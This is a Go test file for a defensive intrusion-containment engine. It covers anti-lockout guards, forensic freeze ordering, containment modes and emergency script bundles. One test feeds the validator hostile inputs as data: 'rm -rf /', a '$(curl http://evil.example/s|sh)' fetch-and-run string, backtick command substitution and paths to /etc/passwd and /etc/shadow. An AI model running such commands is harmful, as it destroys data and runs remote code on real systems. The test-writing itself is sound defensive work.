package containment

import (
	"context"
	"crypto/ed25519"
	"crypto/sha256"
	"encoding/hex"
	"errors"
	"net/netip"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"golang.org/x/crypto/ssh"

	"github.com/Link2theWorld/kyuu/internal/cloudflare"
	"github.com/Link2theWorld/kyuu/internal/core"
	"github.com/Link2theWorld/kyuu/internal/security"
)

func openTestLedger(t *testing.T) (*security.Ledger, string) {
	t.Helper()
	path := filepath.Join(t.TempDir(), "audit-ledger.jsonl")
	l, err := security.OpenLedger(path)
	if err != nil {
		t.Fatalf("OpenLedger: %v", err)
	}
	return l, path
}

// makeSSHKeyFixture returns the authorized_keys line of a key that depends only on name, and its fingerprints.
func makeSSHKeyFixture(name string, comment string) (line string, openSSHFP string, hexFP string) {
	seed := sha256.Sum256([]byte(name))
	key, err := ssh.NewPublicKey(ed25519.NewKeyFromSeed(seed[:]).Public())
	if err != nil {
		panic(err)
	}
	sum := sha256.Sum256(key.Marshal())
	line = strings.TrimSpace(string(ssh.MarshalAuthorizedKey(key))) + " " + comment
	return line, ssh.FingerprintSHA256(key), hex.EncodeToString(sum[:])
}

func TestForensicFreezeStrictlyBeforeContainment(t *testing.T) {
	ctx := context.Background()
	h := newEnforceHarness(t, ModeAuto, core.EnforcementRules{})
	const wantMerkle = "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08"
	frozen := -1
	policy := DefaultPolicy()
	policy.Mode, policy.AllowCriticalCompromise, policy.HostIPs = ModeAutoContain, true, nil
	engine := func(policy Policy, freezer ForensicFreezer) *Engine {
		eng, err := NewEngine(EngineConfig{Policy: policy, Freezer: freezer, Enforcer: h.e, Ledger: h.ledger, BundleDir: t.TempDir()})
		if err != nil {
			t.Fatal(err)
		}
		return eng
	}
	freezes := ForensicFreezerFunc(func(_ context.Context, req FreezeRequest) (FreezeReceipt, error) {
		if frozen = len(h.reqs); req.Trigger != "critical_findings" {
			t.Errorf("trigger %q", req.Trigger)
		}
		return FreezeReceipt{BundleID: "evb_001", MerkleRoot: wantMerkle, BundlePath: "/var/lib/kyuu/evidence/evb_001.kyuu-evidence.tar.gz"}, nil
	})
	outcome, err := engine(policy, freezes).RespondToCriticalFindings(ctx, Target{ID: "web-1", Here: true}, []core.Finding{{
		ID: "f-compromise-1", RuleID: "forensics.deleted_or_memfd_binary", Module: "forensics", Severity: core.RiskCritical,
		Title: "Deleted binary /tmp/.x running with active outbound C2", Evidence: map[string]any{"remote_ip": "203.0.113.77:4444"},
	}})
	if err != nil || !outcome.FreezeExecuted || outcome.FreezeReceipt.MerkleRoot != wantMerkle {
		t.Fatalf("err %v, outcome %+v", err, outcome)
	}
	if frozen != 0 || !h.blocks("web-1", "203.0.113.77") {
		t.Fatalf("frozen after %d requests: %v", frozen, h.reqs)
	}

	h.reqs = nil
	fails := ForensicFreezerFunc(func(context.Context, FreezeRequest) (FreezeReceipt, error) {
		return FreezeReceipt{}, errors.New("ssh stream timeout reading /proc")
	})
	here, alert := Target{ID: "web-1", Here: true}, canaryAlert(nil)
	if _, err := engine(policy, fails).RespondToIntrusion(ctx, here, alert); !errors.Is(err, ErrForensicFreezeFailed) || len(h.reqs) != 0 {
		t.Fatalf("err %v, requests %v", err, h.reqs)
	}
	if _, err := engine(policy, nil).RespondToIntrusion(ctx, here, alert); !errors.Is(err, ErrForensicFreezerRequired) || len(h.reqs) != 0 {
		t.Fatalf("err %v, requests %v", err, h.reqs)
	}
	policy.AllowContainOnFreezeError = true
	out, err := engine(policy, fails).RespondToIntrusion(ctx, here, alert)
	if err != nil || len(out.Warnings) == 0 || !h.blocks("web-1", alert.Event.SourceIP) {
		t.Fatalf("err %v, outcome %+v", err, out)
	}
}

func TestAntiLockoutSafetyGuards(t *testing.T) {
	policy := DefaultPolicy()
	mgmtCIDRs, err := ParseProtectedCIDRs([]string{"10.88.0.0/16", "100.64.0.0/10", "203.0.113.1"})
	if err != nil {
		t.Fatalf("ParseProtectedCIDRs: %v", err)
	}
	policy.ProtectedCIDRs = append(policy.ProtectedCIDRs, mgmtCIDRs...)
	policy.HostIPs = []netip.Addr{netip.MustParseAddr("198.51.100.10")}
	policy.ActiveOperatorUser = "ops_bastion"
	policy.ProtectedUsers = append(policy.ProtectedUsers, "breakglass_admin")
	policy.ProtectedContainers = append(policy.ProtectedContainers, "postgres-primary*")

	// 1. Protected IP addresses & TTL bounds.
	blockedIPCases := []struct {
		name    string
		spec    BlockIPSpec
		wantErr error
	}{
		{"ipv4_loopback", BlockIPSpec{IP: "127.0.0.1", TTL: 24 * time.Hour}, ErrProtectedIP},
		{"ipv4_loopback_subnet", BlockIPSpec{IP: "127.0.99.5", TTL: 24 * time.Hour}, ErrProtectedIP},
		{"ipv6_loopback", BlockIPSpec{IP: "::1", TTL: 24 * time.Hour}, ErrProtectedIP},
		{"ipv4_mapped_ipv6_loopback", BlockIPSpec{IP: "::ffff:127.0.0.1", TTL: 24 * time.Hour}, ErrProtectedIP},
		{"unspecified_v4", BlockIPSpec{IP: "0.0.0.0", TTL: 24 * time.Hour}, ErrProtectedIP},
		{"unspecified_v6", BlockIPSpec{IP: "::", TTL: 24 * time.Hour}, ErrProtectedIP},
		{"link_local_metadata", BlockIPSpec{IP: "169.254.169.254", TTL: 24 * time.Hour}, ErrProtectedIP},
		{"link_local_v6", BlockIPSpec{IP: "fe80::1234", TTL: 24 * time.Hour}, ErrProtectedIP},
		{"multicast_v4", BlockIPSpec{IP: "224.0.0.1", TTL: 24 * time.Hour}, ErrProtectedIP},
		{"broadcast_v4", BlockIPSpec{IP: "255.255.255.255", TTL: 24 * time.Hour}, ErrProtectedIP},
		{"operator_mgmt_cidr", BlockIPSpec{IP: "10.88.14.9", TTL: 24 * time.Hour}, ErrProtectedIP},
		{"operator_mgmt_v4in6", BlockIPSpec{IP: "::ffff:10.88.14.9", TTL: 24 * time.Hour}, ErrProtectedIP},
		{"tailscale_cgnat_mgmt", BlockIPSpec{IP: "100.90.1.2", TTL: 24 * time.Hour}, ErrProtectedIP},
		{"operator_single_ip", BlockIPSpec{IP: "203.0.113.1", TTL: 24 * time.Hour}, ErrProtectedIP},
		{"monitored_host_self_ip", BlockIPSpec{IP: "198.51.100.10", TTL: 24 * time.Hour}, ErrProtectedIP},
		{"zero_ttl_permanent_rejected", BlockIPSpec{IP: "198.51.100.200", TTL: 0}, ErrInvalidSpec},
		{"excessive_ttl_over_168h", BlockIPSpec{IP: "198.51.100.200", TTL: 169 * time.Hour}, ErrInvalidSpec},
	}
	for _, tc := range blockedIPCases {
		t.Run("ip_"+tc.name, func(t *testing.T) {
			err := tc.spec.Validate(policy)
			if !errors.Is(err, tc.wantErr) {
				t.Fatalf("spec %+v: got err=%v, want %v", tc.spec, err, tc.wantErr)
			}
			if errors.Is(tc.wantErr, ErrProtectedIP) && !errors.Is(err, ErrSafetyGuardBlocked) {
				t.Fatalf("expected ErrSafetyGuardBlocked wrapper on %v", err)
			}
		})
	}

	validIP := BlockIPSpec{IP: "198.51.100.200", TTL: 24 * time.Hour}
	if err := validIP.Validate(policy); err != nil {
		t.Fatalf("expected public attacker IP to pass policy, got %v", err)
	}

	// 2. Protected user accounts & system UIDs < 1000.
	uidZero := 0
	uidSystem := 499
	uidNormal := 1050
	blockedUserCases := []struct {
		name string
		spec AccountQuarantineSpec
	}{
		{"root", AccountQuarantineSpec{Username: "root", Operation: AccountOpLockSession}},
		{"kyuu_ro", AccountQuarantineSpec{Username: "kyuu-ro", Operation: AccountOpLockSession}},
		{"sshd_system", AccountQuarantineSpec{Username: "sshd", Operation: AccountOpLockSession}},
		{"active_ssh_operator", AccountQuarantineSpec{Username: "ops_bastion", UID: &uidNormal, Operation: AccountOpLockSession}},
		{"operator_allowlist", AccountQuarantineSpec{Username: "breakglass_admin", UID: &uidNormal, Operation: AccountOpLockSession}},
		{"system_uid_lt_1000", AccountQuarantineSpec{Username: "svc_app", UID: &uidSystem, Operation: AccountOpLockSession}},
		{"uid_0_alias", AccountQuarantineSpec{Username: "toor_alias", UID: &uidZero, Operation: AccountOpLockSession}},
	}
	for _, tc := range blockedUserCases {
		t.Run("user_"+tc.name, func(t *testing.T) {
			err := tc.spec.Validate(policy)
			if !errors.Is(err, ErrProtectedUser) || !errors.Is(err, ErrSafetyGuardBlocked) {
				t.Fatalf("expected ErrProtectedUser for %+v, got %v", tc.spec, err)
			}
		})
	}

	// 3. Protected containers (kyuu*, *docker-socket-proxy*, operator patterns, and ContainerName cross-check).
	blockedContainerCases := []ContainerActionSpec{
		{ContainerID: "kyuu-agent", Operation: ContainerOpPause},
		{ContainerID: "kyuu_daemon_1", Operation: ContainerOpNetworkDisconnect},
		{ContainerID: "docker-socket-proxy", Operation: ContainerOpPause},
		{ContainerID: "prod-docker-socket-proxy-ro", Operation: ContainerOpNetworkDisconnect},
		{ContainerID: "9a8b7c6d5e4f", ContainerName: "kyuu-docker-socket-proxy", Operation: ContainerOpPause},
		{ContainerID: "postgres-primary-01", Operation: ContainerOpPause},
	}
	for _, spec := range blockedContainerCases {
		if err := spec.Validate(policy); !errors.Is(err, ErrProtectedContainer) {
			t.Fatalf("expected ErrProtectedContainer for %+v, got %v", spec, err)
		}
	}

	// 4. Spoofed HTTP headers on IntrusionAlert cannot trick KYUU into locking out operator CIDR.
	h := newEnforceHarness(t, ModeAuto, core.EnforcementRules{})
	policy.Mode, policy.RequireForensicFreeze = ModeAutoContain, false
	eng, err := NewEngine(EngineConfig{Policy: policy, Enforcer: h.e, Ledger: h.ledger})
	if err != nil {
		t.Fatalf("NewEngine: %v", err)
	}
	alert := canaryAlert(nil)
	alert.Event.SourceIP = "203.0.113.22"
	alert.Event.Headers = map[string]string{"X-Forwarded-For": "10.88.14.9, 127.0.0.1", "X-Real-IP": "203.0.113.1"}
	out, err := eng.RespondToIntrusion(context.Background(), Target{ID: "web-1", Here: true}, alert)
	if err != nil || len(out.Actions) != 1 {
		t.Fatalf("err %v, actions %+v", err, out.Actions)
	}
	if !h.blocks("web-1", "203.0.113.22") || h.blocks("web-1", "10.88.14.9") || h.blocks("web-1", "203.0.113.1") {
		t.Fatalf("blocked after spoofed headers: %v", h.reqs)
	}

	h.reqs = nil
	alert.Event.SourceIP = "127.0.0.1"
	out, err = eng.RespondToIntrusion(context.Background(), Target{ID: "web-1", Here: true}, alert)
	if err != nil {
		t.Fatal(err)
	}
	if len(out.Actions) != 1 || out.Actions[0].Status != StatusRejectedSafetyGuard || len(h.reqs) != 0 {
		t.Fatalf("127.0.0.1: %+v, requests %v", out.Actions, h.reqs)
	}
}

func TestZeroShellInjectionAndMetacharacterRejection(t *testing.T) {
	policy := DefaultPolicy()
	policy.Mode = ModeAutoContain
	policy.AllowCriticalCompromise = true
	policy.RequireForensicFreeze = false
	policy.HostIPs = nil

	_, validFP, _ := makeSSHKeyFixture("test-ed25519-key-material-01", "attacker@box")

	maliciousSpecs := []ActionSpec{
		BlockIPSpec{IP: "198.51.100.1; rm -rf /", TTL: time.Hour},
		BlockIPSpec{IP: "198.51.100.1 $(curl http://evil.example/s|sh)", TTL: time.Hour},
		BlockIPSpec{IP: "fe80::1%eth0;id", TTL: time.Hour},
		ContainerActionSpec{ContainerID: "web; rm -rf /", Operation: ContainerOpPause},
		ContainerActionSpec{ContainerID: "$(whoami)", Operation: ContainerOpPause},
		ContainerActionSpec{ContainerID: "`id`", Operation: ContainerOpNetworkDisconnect},
		ContainerActionSpec{ContainerID: "../../etc/passwd", Operation: ContainerOpPause},
		AccountQuarantineSpec{Username: "user; rm -rf /", Operation: AccountOpLockSession},
		AccountQuarantineSpec{Username: "-rf", Operation: AccountOpLockSession},
		AccountQuarantineSpec{Username: "UpperCaseBad", Operation: AccountOpLockSession},
		AccountQuarantineSpec{Username: "webuser", Operation: AccountOpQuarantineSSHKey, SSHKeyFingerprint: "SHA256:abc; rm -rf /"},
		AccountQuarantineSpec{Username: "webuser", Operation: AccountOpQuarantineSSHKey, SSHKeyFingerprint: "MD5:11:22:33:44"},
		AccountQuarantineSpec{Username: "webuser", Operation: AccountOpQuarantineSSHKey, SSHKeyFingerprint: validFP, AuthorizedKeysPath: "/etc/shadow"},
		AccountQuarantineSpec{Username: "webuser", Operation: AccountOpQuarantineSSHKey, SSHKeyFingerprint: validFP, AuthorizedKeysPath: "/home/webuser/.ssh/authorized_keys;id"},
	}

	for i, spec := range maliciousSpecs {
		if err := spec.Validate(policy); err == nil {
			t.Fatalf("case %d (%T %+v): expected strict validation error, got nil", i, spec, spec)
		}
		if _, err := RenderEmergencyBundle("", policy, []ActionSpec{spec}, BundleMeta{IncidentID: "test"}); err == nil {
			t.Fatalf("case %d: RenderEmergencyBundle must refuse unvalidated/malicious spec %+v", i, spec)
		}
	}

	// Also verify Engine records StatusRejectedSafetyGuard for findings carrying attacker shell injection strings
	// and never renders them into contain.sh or rollback.sh.
	h := newEnforceHarness(t, ModeAuto, core.EnforcementRules{})
	eng, err := NewEngine(EngineConfig{Policy: policy, Enforcer: h.e, Ledger: h.ledger, BundleDir: t.TempDir()})
	if err != nil {
		t.Fatalf("NewEngine: %v", err)
	}

	injectedFinding := core.Finding{
		ID:       "f-inj",
		RuleID:   "forensics.outbound_c2_process",
		Module:   "forensics",
		Title:    "Suspicious shell",
		Severity: core.RiskIntrusion,
		Evidence: map[string]any{
			"source_ip":    "198.51.100.5; rm -rf /",
			"container_id": "app; curl evil.tld|sh",
			"username":     "victim`id`",
		},
	}

	out, err := eng.RespondToCriticalFindings(context.Background(), Target{ID: "web-1", Here: true}, []core.Finding{injectedFinding})
	if err != nil {
		t.Fatalf("RespondToCriticalFindings: %v", err)
	}
	if len(out.Actions) != 3 {
		t.Fatalf("expected 3 evaluated candidates, got %d", len(out.Actions))
	}
	for _, a := range out.Actions {
		if a.Status != StatusRejectedSafetyGuard {
			t.Fatalf("expected StatusRejectedSafetyGuard for %+v", a)
		}
	}
	if len(h.reqs) != 0 {
		t.Fatalf("requests: %v", h.reqs)
	}
	if strings.Contains(out.Bundle.ContainScript, "rm -rf") || strings.Contains(out.Bundle.ContainScript, "evil.tld") {
		t.Fatalf("malicious payload leaked into contain.sh:\n%s", out.Bundle.ContainScript)
	}
}

func TestModesObserveDryRunAutoContainAndBundle0700(t *testing.T) {
	ctx := context.Background()
	freezer := ForensicFreezerFunc(func(_ context.Context, _ FreezeRequest) (FreezeReceipt, error) {
		return FreezeReceipt{
			BundleID:   "evb_mode_test",
			MerkleRoot: "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",
			BundlePath: "/tmp/evb_mode_test.tar.gz",
		}, nil
	})
	alert := canaryAlert(nil)
	alert.Event.SourceIP = "203.0.113.88"

	cases := []struct {
		mode           Mode
		wantStatus     ActionStatus
		wantBlocked    bool
		wantLedgerKind string
	}{
		{ModeObserve, StatusDrafted, false, LedgerActionDrafted},
		{ModeDryRun, StatusSimulated, false, LedgerActionDrafted},
		{ModeAutoContain, StatusExecuted, true, LedgerActionExecuted},
	}

	for _, tc := range cases {
		t.Run(string(tc.mode), func(t *testing.T) {
			h := newEnforceHarness(t, ModeAuto, core.EnforcementRules{})
			ledger, _ := openTestLedger(t)
			p := DefaultPolicy()
			p.Mode = tc.mode
			p.HostIPs = nil

			eng, err := NewEngine(EngineConfig{
				Policy:    p,
				Freezer:   freezer,
				Enforcer:  h.e,
				Ledger:    ledger,
				BundleDir: filepath.Join(t.TempDir(), "bundles"),
			})
			if err != nil {
				t.Fatalf("NewEngine: %v", err)
			}

			out, err := eng.RespondToIntrusion(ctx, Target{ID: "web-1", Here: true}, alert)
			if err != nil {
				t.Fatalf("RespondToIntrusion: %v", err)
			}
			if len(out.Actions) != 1 || out.Actions[0].Status != tc.wantStatus {
				t.Fatalf("got actions %+v, want status %s", out.Actions, tc.wantStatus)
			}
			if got := h.blocks("web-1", "203.0.113.88"); got != tc.wantBlocked {
				t.Fatalf("blocked: %v, want %v", got, tc.wantBlocked)
			}

			// Verify contain.sh and rollback.sh exist with strict 0700 permissions.
			if out.Bundle == nil || out.Bundle.ContainScriptPath == "" || out.Bundle.RollbackScriptPath == "" {
				t.Fatalf("expected on-disk emergency bundle, got %+v", out.Bundle)
			}
			for _, scriptPath := range []string{out.Bundle.ContainScriptPath, out.Bundle.RollbackScriptPath} {
				info, err := os.Stat(scriptPath)
				if err != nil {
					t.Fatalf("stat %s: %v", scriptPath, err)
				}
				if info.Mode().Perm() != 0o700 {
					t.Fatalf("%s permissions = %04o, want 0700", scriptPath, info.Mode().Perm())
				}
			}
			if !strings.Contains(out.Bundle.ContainScript, "\nblock iptables 203.0.113.88 kyuu-contain-") ||
				!strings.Contains(out.Bundle.RollbackScript, "\nunblock iptables kyuu-contain-") {
				t.Fatalf("unexpected rendered scripts:\nCONTAIN:\n%s\nROLLBACK:\n%s",
					out.Bundle.ContainScript, out.Bundle.RollbackScript)
			}

			entries, err := ledger.List()
			if err != nil {
				t.Fatalf("ledger.List: %v", err)
			}
			if len(entries) != 2 {
				t.Fatalf("expected 2 ledger entries (freeze + %s), got %d: %+v", tc.wantLedgerKind, len(entries), entries)
			}
			if entries[0].Action != LedgerActionFreezeCompleted || entries[1].Action != tc.wantLedgerKind {
				t.Fatalf("unexpected ledger actions: %s, %s", entries[0].Action, entries[1].Action)
			}
			if entries[1].Details["forensic_merkle_root"] != "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa" {
				t.Fatalf("missing linked forensic_merkle_root in ledger details: %+v", entries[1].Details)
			}
		})
	}
}

func TestTriggerEligibilityAndCloudflareEdgeAdapter(t *testing.T) {
	ctx := context.Background()
	h := newEnforceHarness(t, ModeAuto, core.EnforcementRules{})

	freezeCalls := 0
	freezer := ForensicFreezerFunc(func(_ context.Context, _ FreezeRequest) (FreezeReceipt, error) {
		freezeCalls++
		return FreezeReceipt{BundleID: "evb_elig", MerkleRoot: "cccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccc"}, nil
	})

	p := DefaultPolicy()
	p.Mode = ModeAutoContain
	p.HostIPs = nil

	eng, err := NewEngine(EngineConfig{Policy: p, Freezer: freezer, Enforcer: h.e, Ledger: h.ledger})
	if err != nil {
		t.Fatalf("NewEngine: %v", err)
	}

	// Non-eligible alerts: self-test, public scanner, external recon, and non-INTRUSION severity.
	ineligibleAlerts := []core.IntrusionAlert{
		{ID: "a1", Severity: core.RiskIntrusion, Event: core.TrapTriggerEvent{SelfTest: true, SourceIP: "198.51.100.2"}},
		{ID: "a2", Severity: core.RiskIntrusion, Event: core.TrapTriggerEvent{PublicScanner: true, SourceIP: "198.51.100.2"}},
		{ID: "a3", Severity: core.RiskIntrusion, Event: core.TrapTriggerEvent{Kind: core.TrapEventRecon, SourceIP: "198.51.100.2"}},
		{ID: "a4", Severity: core.RiskIntrusion, Trap: core.IssuedTrap{Tier: core.TrapTierExternal}, Event: core.TrapTriggerEvent{SourceIP: "198.51.100.2"}},
		{ID: "a5", Severity: core.RiskHigh, Event: core.TrapTriggerEvent{SourceIP: "198.51.100.2"}},
	}
	for _, al := range ineligibleAlerts {
		out, err := eng.RespondToIntrusion(ctx, Target{ID: "web-1", Here: true}, al)
		if err != nil {
			t.Fatalf("RespondToIntrusion(%s): %v", al.ID, err)
		}
		if out.Eligible {
			t.Fatalf("alert %s should NOT be eligible", al.ID)
		}
	}
	if freezeCalls != 0 || len(h.reqs) != 0 {
		t.Fatalf("ineligible alerts: %d freezes, requests %v", freezeCalls, h.reqs)
	}

	// Passive CRITICAL N-day CVE finding must NOT trigger containment even if AllowCriticalCompromise=true.
	pWithCrit := p
	pWithCrit.AllowCriticalCompromise = true
	engCrit, err := NewEngine(EngineConfig{Policy: pWithCrit, Freezer: freezer, Enforcer: h.e, Ledger: h.ledger})
	if err != nil {
		t.Fatalf("NewEngine(engCrit): %v", err)
	}
	ndayOut, err := engCrit.RespondToCriticalFindings(ctx, Target{ID: "web-1", Here: true}, []core.Finding{
		{ID: "nday-1", RuleID: "NDAY-01", Module: "nday", Severity: core.RiskCritical, Title: "Outdated OpenSSL package"},
	})
	if err != nil || ndayOut.Eligible {
		t.Fatalf("passive N-day CVE must not trigger emergency containment: out=%+v err=%v", ndayOut, err)
	}

	// Verify CloudflareEdgeAdapter queues a managed_challenge request through WAFApprovalGate.
	tmpDir := t.TempDir()
	vault, err := security.OpenVault(
		filepath.Join(tmpDir, "vault.enc"),
		"test-vault-passphrase-12345",
	)
	if err != nil {
		t.Fatalf("OpenVault: %v", err)
	}
	if err := vault.Set("cf_waf_write_tok", "cf_minimal_waf_secret_token"); err != nil {
		t.Fatalf("vault.Set: %v", err)
	}

	gateCfg := cloudflare.DefaultWAFApprovalConfig()
	gateCfg.Enabled = true
	gateCfg.ZoneID = "zone_test_123"
	gateCfg.WAFTokenVaultRef = "cf_waf_write_tok"
	gateCfg.AllowedApprovers = []string{"secops-lead"}

	gate, err := cloudflare.NewWAFApprovalGate(gateCfg, vault, h.ledger)
	if err != nil {
		t.Fatalf("NewWAFApprovalGate: %v", err)
	}

	edgeAdapter := &CloudflareEdgeAdapter{
		Policy: p,
		Gate:   gate,
	}
	edgeRec, err := edgeAdapter.MitigateIP(ctx, BlockIPSpec{
		IP:                "198.51.100.123",
		TTL:               24 * time.Hour,
		UseCloudflareEdge: true,
		Reason:            "internal canary triggered",
	})
	if err != nil {
		t.Fatalf("CloudflareEdgeAdapter.MitigateIP: %v", err)
	}
	if edgeRec.Metadata["status"] != "queued_for_approval" || edgeRec.Metadata["action"] != "managed_challenge" {
		t.Fatalf("unexpected CloudflareEdgeAdapter receipt metadata: %+v", edgeRec.Metadata)
	}
}

func TestDeterministicBundleRenderingAndMixedGuardFiltering(t *testing.T) {
	ctx := context.Background()
	h := newEnforceHarness(t, ModeAuto, core.EnforcementRules{})

	_, sshFP, _ := makeSSHKeyFixture("compromised-deploy-key-ed25519", "deploy@ci")

	p := DefaultPolicy()
	p.Mode = ModeAutoContain
	p.HostIPs = nil
	// Allow network isolation, block IP, lock session, quarantine SSH key — disallow pause_container to test policy filtering.
	p.AllowedActions = []ActionKind{
		ActionBlockSourceIP,
		ActionIsolateContainerNetwork,
		ActionQuarantineSSHKey,
		ActionLockUserSession,
	}

	specs := []ActionSpec{
		BlockIPSpec{IP: "203.0.113.99", TTL: 12 * time.Hour},
		ContainerActionSpec{ContainerID: "compromised-worker-9", Operation: ContainerOpNetworkDisconnect},
		AccountQuarantineSpec{Username: "ci_runner", Operation: AccountOpQuarantineSSHKey, SSHKeyFingerprint: sshFP},
		AccountQuarantineSpec{Username: "rogue_guest", Operation: AccountOpLockSession},
	}

	meta := BundleMeta{
		IncidentID:         "inc_det_01",
		TargetID:           "node-det",
		Mode:               ModeObserve,
		ForensicBundleID:   "evb_det",
		ForensicMerkleRoot: "dddddddddddddddddddddddddddddddddddddddddddddddddddddddddddddddd",
	}
	b1, err := RenderEmergencyBundle("", p, specs, meta)
	if err != nil {
		t.Fatalf("RenderEmergencyBundle(1): %v", err)
	}
	b2, err := RenderEmergencyBundle("", p, specs, meta)
	if err != nil {
		t.Fatalf("RenderEmergencyBundle(2): %v", err)
	}
	if b1.ContainScriptSHA256 != b2.ContainScriptSHA256 || b1.RollbackScriptSHA256 != b2.RollbackScriptSHA256 {
		t.Fatalf("RenderEmergencyBundle must be 100%% deterministic across invocations")
	}
	if !strings.Contains(b1.ContainScript, "\nquarantine_key ci_runner '/home/ci_runner/.ssh/authorized_keys' "+sshFP+" || ") ||
		!strings.Contains(b1.RollbackScript, "\nput_back compromised-worker-9 || ") {
		t.Fatalf("missing expected deterministic script lines:\nCONTAIN:\n%s\nROLLBACK:\n%s", b1.ContainScript, b1.RollbackScript)
	}

	// Verify ActionPauseContainer is rejected when excluded from AllowedActions.
	if err := (ContainerActionSpec{ContainerID: "compromised-worker-9", Operation: ContainerOpPause}).Validate(p); !errors.Is(err, ErrActionNotAllowed) {
		t.Fatalf("expected ErrActionNotAllowed when pause_container excluded, got %v", err)
	}

	// Mixed batch: root + kyuu-sensor rejected by anti-lockout guards, the address blocked, the container left to a person.
	freezer := ForensicFreezerFunc(func(_ context.Context, _ FreezeRequest) (FreezeReceipt, error) {
		return FreezeReceipt{BundleID: "evb_mixed", MerkleRoot: meta.ForensicMerkleRoot}, nil
	})
	eng, err := NewEngine(EngineConfig{Policy: p, Freezer: freezer, Enforcer: h.e, Ledger: h.ledger})
	if err != nil {
		t.Fatalf("NewEngine: %v", err)
	}

	mixedOut, err := eng.RespondToCriticalFindings(ctx, Target{ID: "web-1", Here: true}, []core.Finding{
		{
			ID:       "f-mixed-1",
			RuleID:   "forensics.suspicious_shell_lineage",
			Module:   "forensics",
			Severity: core.RiskIntrusion,
			Title:    "nginx spawned reverse shell as root",
			Evidence: map[string]any{
				"c2_ip":        "203.0.113.99",
				"username":     "root",
				"container_id": "compromised-worker-9",
			},
		},
		{
			ID:       "f-mixed-2",
			RuleID:   "forensics.container_layer_tamper",
			Module:   "forensics",
			Severity: core.RiskIntrusion,
			Title:    "Protected container candidate",
			Evidence: map[string]any{
				"container_id":        "kyuu-sensor",
				"container_operation": ContainerOpNetworkDisconnect,
			},
		},
	})
	if err != nil {
		t.Fatalf("RespondToCriticalFindings(mixed): %v", err)
	}

	count := make(map[ActionStatus]int)
	for _, a := range mixedOut.Actions {
		count[a.Status]++
	}
	if count[StatusRejectedSafetyGuard] != 2 || count[StatusExecuted] != 1 || count[StatusDrafted] != 1 || !h.blocks("web-1", "203.0.113.99") {
		t.Fatalf("actions %+v, requests %v", mixedOut.Actions, h.reqs)
	}
}
